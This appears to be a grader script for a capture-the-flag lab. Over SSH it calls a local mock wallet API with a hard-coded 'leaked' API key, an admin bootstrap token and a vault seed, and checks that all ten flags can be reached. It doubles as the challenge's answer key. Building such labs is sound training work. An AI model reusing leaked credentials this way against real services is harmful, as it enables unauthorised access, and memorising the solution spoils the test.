#!/usr/bin/env bash
# verify.sh -- proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every curl, so any
# NAT/port quirks of this qemu test rig never matter.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2212
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=60)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'pocketglass-noob-firstboot:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Service status =="
SSH "systemctl is-active pocketglass.service"

echo "== Flag 1 (ping) =="
R=$(SSH "curl -s http://127.0.0.1:5000/api/ping")
check 1 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_1'])")"

echo "== Flags 2-5 via leaked key =="
R=$(SSH "curl -s -H 'X-Api-Key: dwp_live_7f3a9c21e6b84d0192be5a71c8f0d3aa' http://127.0.0.1:5000/api/balance")
check 2 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_2'])")"
R=$(SSH "curl -s -H 'X-Api-Key: dwp_live_7f3a9c21e6b84d0192be5a71c8f0d3aa' http://127.0.0.1:5000/api/transactions")
check 3 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_3'])")"
R=$(SSH "curl -s -H 'X-Api-Key: dwp_live_7f3a9c21e6b84d0192be5a71c8f0d3aa' http://127.0.0.1:5000/api/profile")
check 4 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_4'])")"
R=$(SSH "curl -s -H 'X-Api-Key: dwp_live_7f3a9c21e6b84d0192be5a71c8f0d3aa' http://127.0.0.1:5000/api/support/ticket")
check 5 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_5'])")"

echo "== Flags 6-9 via admin token =="
R=$(SSH "curl -s -H 'X-Admin-Token: dwp_admin_bootstrap_4b1e9f7a2d' http://127.0.0.1:5000/api/admin/ping")
check 6 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_6'])")"
R=$(SSH "curl -s -H 'X-Admin-Token: dwp_admin_bootstrap_4b1e9f7a2d' http://127.0.0.1:5000/api/admin/users")
check 7 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_7'])")"
R=$(SSH "curl -s -H 'X-Admin-Token: dwp_admin_bootstrap_4b1e9f7a2d' http://127.0.0.1:5000/api/admin/users/1")
check 8 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_8'])")"
R=$(SSH "curl -s -H 'X-Admin-Token: dwp_admin_bootstrap_4b1e9f7a2d' http://127.0.0.1:5000/api/admin/vault/seed")
check 9 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['flag_9'])")"

echo "== Flag 10 (root, vault unlock) =="
R=$(SSH "curl -s -X POST -H 'X-Admin-Token: dwp_admin_bootstrap_4b1e9f7a2d' -H 'Content-Type: application/json' -d '{\"seed\":\"QJ-4471-ROSEWOOD\"}' http://127.0.0.1:5000/api/admin/vault/unlock")
check 10 "$(echo "$R" | python3 -c "import sys,json;print(json.load(sys.stdin)['root_flag'])")"

echo
echo "All 10 flags verified."
